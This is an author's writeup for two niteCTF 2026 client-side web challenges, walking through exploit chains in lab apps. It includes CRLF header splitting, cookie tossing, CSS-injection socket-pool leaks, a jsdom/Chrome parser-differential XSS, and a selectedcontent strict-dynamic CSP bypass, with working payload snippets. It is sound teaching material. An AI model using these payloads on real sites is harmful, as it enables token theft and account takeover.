+++
title = "niteCTF'26: OLT & OMT author writeup"
date = 2026-12-16
draft = false
summary = "author writeup for the two client side web challenges I made for niteCTF 2026. OLT abuses chrome's socket pool as an oracle to steal a CSRF token through CSS, OMT goes through a parser differential, a selectedcontent CSP bypass, cookie tossing and the navigation API to steal a code out of the bot's tab history."
tags = ["web", "xss", "xs-leaks", "ctf"]
+++

First time writing web challenges. I've authored rev and crypto before but never a full client side chain, and from the author side it's a whole different headache coz you have to think of every way out before the players do. Last year I wanted to make a leaks challenge and ran out of time so this year was kind of a revenge arc.

OLT came out in the first wave and ended with 68 solves. OMT I made mid CTF because I was pissed that OLT got so many solves, it went out in the third wave and ended with 31. Source for both is up on the [niteCTF 2026 repo](https://github.com/Cryptonite-MIT/nitectf-2026/tree/main/webex) if you want to follow along.

I'm writing this from the author side, so more of how the chain came together and why things are the way they are. Three players wrote really good writeups from the solver side which I've linked at the end, and they did a few things differently from me which I'll point out as I go.

---

## OLT

**Category:** web / xs-leaks  
**Flag:** `nite{0n3_l45t_n1t3_w1th_th3_g4ng}`  
**Solves:** 68

> *It's the support team's last night shift, and the break-glass credential is still in the staff vault. You're just a customer... for now.*

### the idea

The whole challenge comes from one browser quirk. Chrome only keeps 6 connections open per host, and usually you only ever notice that when something is being slow. But if you can make the victim's page hold some of those sockets, you can measure how many are left from a completely different origin. That's an oracle and I really wanted to build a challenge around it.

So I worked backwards from there. I needed an endpoint that holds a request open for as long as you ask it to, which became `/api/live/poll?timeout=`. I needed a way to make the admin's page fire those requests only when something is true, so CSS injection. I needed somewhere to run JS that's same site with the app but not same origin, so an attachment host. And then I had to shut every other leak, which is why the helpdesk has `default-src 'self'`, COOP, CORP and `no-store` on everything. Frames, popups, cache probing, outbound requests, all dead. The socket pool is the only thing left.

What came out of that is Tessera, a helpdesk where customers open tickets with screenshots and can escalate a ticket link to an admin for review.

### what you need

Flag is at `/staff/vault` and admins and agents can read it. Only an admin can make you an agent:

```js
app.post('/staff/members', requireRole('admin'), async (req, res) => {
  const target = String(req.body.username || '');
  const role = String(req.body.role || '');
  if (!['agent', 'customer'].includes(role) || target === 'admin' || !await getUser(target)) { /* ... */ }
  await redis.hSet(`user:${target}`, 'role', role);
```

Every POST checks `_csrf` against a token that's made once per session and never changes. So you need the admin's CSRF token, you need the admin's browser to POST it for you, and then you read the vault as yourself.

The bot logs in as admin, opens whatever you escalate and stays for 75 seconds. Popups are allowed but it kills every popup 3 seconds after it opens. Escalation only takes links to `helpdesk.tessera.test` or `files.tessera.test`.

### getting script on the files host

Attachments go through a magic byte check and get stored as `/srv/files/<32 hex>`, nginx serves them on a separate vhost:

```nginx
location ~ "^/(?<fid>[a-f0-9]{32})/(?<fname>[^/]+)$" {
    alias /srv/files/$fid;
    add_header Content-Disposition 'inline; filename="$fname"' always;
    add_header Content-Security-Policy "default-src 'none'; img-src 'self'; style-src 'unsafe-inline'; sandbox" always;
    add_header X-Content-Type-Options nosniff always;
}
```

Only `$fid` decides which file you get, the filename in the URL can be anything you want and nginx picks the content type off its extension. So `/<fid>/x.html` already comes back as `text/html`, the sandbox just kills it.

The bug is that nginx regex captures hold the decoded URI and `add_header` writes it out as is. Ask for `/<fid>/a%0d%0a%0d%0a.html` and the headers end right inside `Content-Disposition`, the CSP and `nosniff` fall into the body where they don't do anything. The file still has to pass the magic byte check so it's `GIF89a<script>...</script>` (switch used a PNG header, same thing). One thing that'll get you is that `Content-Length` is still the stored file size and the headers that fell into the body eat into that, so pad the end of your file or the script gets cut off. Also the app's own attachment links double encode the filename so you have to build the split URL yourself and escalate that.

gokong found a cleaner place for this which I didn't see coming. Port 8081 only has the files vhost on it, so `http://helpdesk.tessera.test:8081/<fid>/...` gets served by the files server but under the helpdesk hostname, and since cookies don't care about ports you can set cookies straight for the helpdesk from there.

### okay but what can that script actually do

Not much on its own. You're on a different origin, the session cookie is httpOnly, the vault sends `default-src 'none'; frame-ancestors 'none'` and everything on the helpdesk has COOP and CORP. You can send credentialed requests to the helpdesk since it's same site and the cookie is Lax, but you can't read a single response back.

What you can do is talk to the API. `/api/v1` has wide open CORS with Bearer auth, and your own token is sitting on the settings page:

```js
api.put('/theme', async (req, res) => {
  const theme = cleanTheme(req.body);
  if (!theme) return res.status(400).json({ error: 'invalid colour value' });
  await redis.hSet(`user:${req.apiUser}`, 'theme', JSON.stringify(theme));
```

That only sets *your* theme though, the admin can't have a theme at all.

### putting your stylesheet on the admin's page

Every page loads `/theme.css` and it renders the theme of whoever the session cookie belongs to on that particular request. The page and the stylesheet are two separate requests and nothing says they need to carry the same session.

From the files host you can set a cookie for all of `tessera.test`, just scoped to that one path:

```js
document.cookie = `tessera_sid=${OUR_SID}; domain=tessera.test; path=/theme.css`;
```

Now for `/theme.css` the browser sends both cookies with the longer path first and express-session just takes the first one, so the stylesheet is yours. Every other request, including the page that has the CSRF token in it, still goes as the admin. If you toss it on `/` instead the whole page becomes yours and there's nothing on it to steal lol.

### CSS without a closing brace

The six colour fields go straight into this:

```css
.topbar { background-color: ${primary} }
.topbar a, .topbar .linkish { color: ${onPrimary} }
.content a, .foot a { color: ${accent} }
.panel { background-color: ${surface} }
.panel, .topbar, .foot { border-color: ${border} }
h1, h2 { color: ${heading} }
```

`cleanTheme` blocks `}`, `<` and `\` so no `\7d` either. You can't close `.topbar` but you don't really need to, you open a nested rule and the template's own `}` closes it for you:

```
#7a8896;html:has([content^="ab"]) &{background-image:url(/api/live/poll?timeout=900)
```

The token is in `<meta name="csrf-token" content="...">` on every page and also in the hidden `_csrf` input of the logout form inside `.topbar`, switch went for that one with `&:has(input[name="_csrf"][value^=...])`.

Now here's the trap if you want more than one condition per page load. The `}` you borrowed was `.topbar`'s, so everything after your first payload is now nested inside `.topbar`. On the next line `&` means `.topbar .topbar a, ...` which matches nothing, and your second payload just never fires. Nothing tells you this, the only way you see it is by looking at the parsed stylesheet in devtools. The way out is a selector that doesn't care what `&` is, `X:not(&)` matches every `X` that isn't the parent, so if you use a different element per field you get six rules that fire on their own:

| field | target |
|---|---|
| primary | `&` |
| onPrimary | `body:not(&)` |
| accent | `.foot:not(&)` |
| surface | `.panel:not(&)` |
| border | `main:not(&)` |
| heading | `h1:not(&)` |

If you only ever ask one question per load you never run into this at all, which is how both gokong and switch went through without noticing it.

### reading it back

Every rule that matches makes the admin's page fetch a long poll, and each long poll sits on one socket for `timeout` ms. The script on the files host opens the helpdesk in a popup, which is the admin's page with your stylesheet on top, waits for it to load and then checks how many sockets are left.

My exploit puts six conditions on the page and fires six probes of its own. However many conditions matched, that many probes get stuck in the queue, so you just count the slow ones:

```js
async function query(conds) {
  await setTheme(conds);
  window.open(H + '/?r=' + rnd(), '_blank', 'noopener');
  await sleep(SETTLE);
  const t0 = performance.now();
  const times = await Promise.all(Array.from({ length: 6 }, () => probe(t0)));
  return times.filter(t => t > P * 1.5).length;
}
```

The six conditions are thresholds on the next byte, "below b1", "below b2" and so on, so the count tells you which of 7 buckets the byte falls in. 256 goes to 37 to 6 to 1, three loads a byte and 48 for the whole token, which takes around 50 of the 75 seconds.

Stuff that took me the longest to get right while building it: the probes have to be credentialed or they land in a different pool and never queue behind the popup at all. You want to calibrate first with one load where nothing is true and one with three conditions you know are true, so you know what stuck looks like on that box before you trust anything. Every load needs a fresh URL inside `url()` otherwise chrome serves it from cache and never touches a socket. And you have to let each popup drain before the next one, a long poll from the last round still sitting on a socket reads as a match in the next.

The players did it differently and honestly it worked just as well. switch held five sockets themselves and fired one probe with a 200 ms abort so it's just one bit per load. gokong stacked a bunch of `url()`s on one rule and kept reusing the same popup by changing its `location` inside that 3 second window. Both did plain bit by bit search, 128 loads, and fit it in by sending the next theme PUT while the current load was still being measured.

### promotion

```js
fetch('http://helpdesk.tessera.test/staff/members', {
  method: 'POST', mode: 'no-cors', credentials: 'include',
  body: new URLSearchParams({ _csrf: token, username: ME, role: 'agent' }),
});
```

It's same site so the admin's cookie goes along, you're an agent now and `/staff/vault` gives you the flag.

---

## OMT

**Category:** web / client-side  
**Flag:** `nite{w41t_l3t5_d0_1t_0n3_m0r3_t1m3}`  
**Solves:** 31

> *One More Time*

### the idea

There were two chrome things I'd been sitting on for a while and both come from customizable select. Chrome 135+ stopped throwing away tags inside `<select>`, older parsers including jsdom still do, so anything that validates HTML with jsdom and then lets chrome render it now disagrees with chrome about what's inside a select. The other one was a strict-dynamic bypass through `<selectedcontent>`, [crbug 585891788](https://issues.chromium.org/issues/585891788), which got fixed upstream with [WPT PR 65557](https://github.com/web-platform-tests/wpt/pull/65557).

The first one gets HTML past a validator and the second one turns that HTML into script under a nonce CSP. But that's just an XSS and that's way too short for a third wave challenge, so I built the app such that wherever your XSS lands first is useless, and getting to the place that actually matters takes a few hops through stuff the browser does on its own. The bot pins Chrome for Testing `160.0.8166.0` which is from before the fix.

Palimpsest is a notes app. Notes are raw HTML checked against an allowlist and you can send a note to the archive desk where an archivist reviews it in a preview frame.

### what you need

```js
app.get('/api/desk/escrow', asyncRoute(async (req, res) => {
  if (!req.user || req.user.role !== 'archivist') return res.status(404).json({ error: 'not_found' });
  if (!tokensMatch(req.get('x-csrf-token'), req.session.csrf)) return res.status(403).json({ error: 'invalid_csrf' });
  if (!tokensMatch(req.get('x-desk-shift'), req.session.shift)) return res.status(403).json({ error: 'shift_required' });
  res.json({ key: ESCROW_KEY, holder: req.user.name });
}));
```

Archivist session, their CSRF token in a header and a shift code in another header. Custom headers means it has to be a `fetch` from script running on `palimpsest.test`, nothing else gets you there.

The shift code is the fun one. It's generated once an hour and the only place it ever shows up is the redirect after login:

```js
res.redirect(next === '/notes' ? `/desk?shift=${shift.code}` : next);
```

It's never written into any page, it only exists in the archivist's tab history and that was the whole point of it.

The bot logs in, opens `/desk/<sid>` and sits there for 10 seconds. It can't resolve anything except the two app hostnames and popup blocking is on, so whatever you leak has to come back through the app itself. The archivist can comment on any note and you can read the comments on your own notes, so that's your way out.

### getting past the validator

`markup.js` parses the note with `JSDOM.fragment`, walks every element and rejects anything that's not on the allowlist. It doesn't rewrite anything so what gets stored is exactly what you sent. `select`, `option` and `optgroup` are allowed, `script`, `style`, `meta`, `button` and `selectedcontent` aren't.

In jsdom's "in select" mode a start tag like `<style>` just gets dropped so the tokenizer never switches to raw text. Chrome keeps it, and whatever's inside `<style>` is raw text till `</style>`. Put a quote in the right spot and both parsers end up reading two different documents:

```html
<select><style><option title="</style><script>X</script>">
```

jsdom sees one `<option>` with a long title and lets it through, chrome sees a style block and then an actual `<script>`. Only catch is your payload can't have a `"` in it. `<xmp>` does the exact same thing and that's what most players went with.

### getting past the nonce

```
script-src 'nonce-RANDOM' 'strict-dynamic'
```

New nonce every response, no inline handlers, `base-uri 'none'`. A script that came out of the parser needs the nonce and one that was created by script doesn't.

The print view and the preview also stream the page with the new declarative partial updates (`<?start name=...>` placeholders that get filled later by `<template for=...>`). It looks like exactly the place a CSP bug would be hiding and k0w4lzk1 spent a good while in there, but the bug isn't in it.

The pinned version is the hint here. In that build `ScriptLoader::PrepareScript` clears the parser inserted flag at the top and only puts it back further down. If the script isn't connected to the document at that point it bails early with the flag still cleared and the script not marked as started, so if it gets connected again later chrome prepares it a second time and now it looks like something script inserted, which `strict-dynamic` happily lets through.

And the parser can do both of those for you:

```html
<select><button><selectedcontent>
  <b><option selected><div><script>JS</script></b></div></option>
</selectedcontent></button></select>
```

`<selectedcontent>` mirrors whatever option is selected, and rebuilding that mirror while the parser is still inside the option leaves the subtree with your script detached. `</script>` hits the early return, then `</b>` shows up in the wrong order, the adoption agency algorithm moves the `<div>` back somewhere connected and the script runs.

Put that together with the differential and you get what the official solver stores:

```html
<select><button><selectedcontent><b><option selected><div><style><option title="</style>
<script>JS</script>
</b></div></option></selectedcontent></button></select>EXTRA">
```

jsdom drops everything except the select and the option and reads the rest as one attribute, chrome builds all of it.

This only fires where the note actually goes through the parser, so `/notes/<id>/print` and the preview at `render.palimpsest.test/v/<token>`. The owner view does `target.innerHTML = data.body` and scripts never run from that.

### out of the preview frame

The desk frames `render.palimpsest.test/v/<token>` with `sandbox="allow-scripts allow-same-origin"`. So your script runs there but it's the wrong origin, no session, no top navigation, no popups. Two things still work from in there though.

First is cookies. `render.palimpsest.test` and `palimpsest.test` are different origins but the same site, so the frame can set a cookie for the parent domain. Same trick as OLT just a different path:

```js
document.cookie = `psid=${OUR_SID}; domain=palimpsest.test; path=/notes`;
```

Under `/notes` the app sees you now, `/desk` and `/api` still see the archivist.

Second is one message. `review.js` lets the preview ask the desk to open a note:

```js
const NOTE = /^\/notes\/[a-f0-9]{16}$/;
// ...
} else if (msg.type === 'open' && typeof msg.href === 'string') {
  const url = new URL(msg.href, location.href);
  if (url.origin === location.origin) {
    if (NOTE.test(url.pathname)) location.assign(url.pathname);
```

So the frame posts `{type:'open', href:'/notes/<A>'}` and the archivist's whole tab goes to your note on the main origin. Notes are owner only, but because of the cookie the owner is you.

### innerHTML to the real parser

Note A's page puts the body in with `innerHTML` so no script there, and the regex won't let you ask for `/print` directly. But a `<meta http-equiv=refresh>` still works when it comes in through `innerHTML`, and CSP has nothing for it:

```html
<meta http-equiv=refresh content='0;url=/notes/<B>/print'>
```

The tab moves to B's print view, still under `/notes` so it's still your session, and this time the body is streamed through the parser on `palimpsest.test`. The bypass fires again and now you're finally running on the origin that matters. k0w4lzk1 did it with a single note that refreshes to its own `/print`, which works too and is the version drawn below.

### the shift code

CSRF token is easy now, `fetch('/desk')` goes with the archivist's cookie and the token's right there in the page.

The shift code is the `?shift=` from the login redirect, a couple of entries back in this same tab. `navigation.entries()` lists them, but the app sends `Referrer-Policy: no-referrer` on everything and under that the entries come back with `url` as `null`:

But if you actually go to one of them, the `navigate` event tells you where you're headed and `destination.url` doesn't get nulled:

```js
navigation.addEventListener('navigate', e => {
  if (e.navigationType == 'traverse')
    fetch(`/api/notes/${B}/comments`, {
      method: 'POST', keepalive: true,
      headers: { 'content-type': 'application/json', 'x-csrf-token': t },
      body: JSON.stringify({ text: e.destination.url }),
    });
});
navigation.traverseTo(navigation.entries()[1].key);
```

Entry 1 is always `/desk?shift=...` since 0 is `/login` and 2 is `/desk/<sid>`. Count from the front, coz depending on timing the refresh sometimes replaces the note's entry and sometimes adds a new one, so counting back from where you are breaks.

You can't cancel a cross document traversal so the tab leaves right away, and you get exactly one `keepalive` request out while the page unloads. That's not enough to call escrow and then also post what it returns.

And that's where the name comes from. The shift code is global and stays the same for an hour, so you leak it on the first visit, bake it into note B, submit again, and on the second visit the print page just does:

```js
fetch('/api/desk/escrow', { headers: { 'x-csrf-token': t, 'x-desk-shift': SHIFT } })
  .then(r => r.json())
  .then(j => /* post j.key as a comment on B */);
```

and the key shows up in your comments. One more time :)

### the two minute solve

The team that won the whole event solved OMT in under two minutes. Agents go brrrrrrrrrrrrrrrrrrrrr.

Their script used `<xmp>` for the differential and `<script src='data:text/javascript;base64,...'>` instead of an inline script, the reparented script gets trusted by `strict-dynamic` either way. Everything after that was the same route, cookie toss, refresh bridge, two visits. Watching a challenge I added mid CTF go down that fast was a bit painful ngl but it was genuinely impressive.

---

## writeups you should read

- [gokong on OLT](https://gokongggggggg.github.io/Portfolio/writeups/nitectf-olt.html), the `:8081` hostname trick and a really careful bit by bit oracle with popup reuse
- [switch on OLT](https://switch-blog.vercel.app/blog/2), fill five sockets yourself and read one bit per load
- [k0w4lzk1 on OMT](https://k0w4lzk1.is-cool.dev/blog/nitectf26), best explanation of the `PrepareScript` bypass I've seen and the dead ends in the streaming code

Thanks to everyone who played and wrote these up.
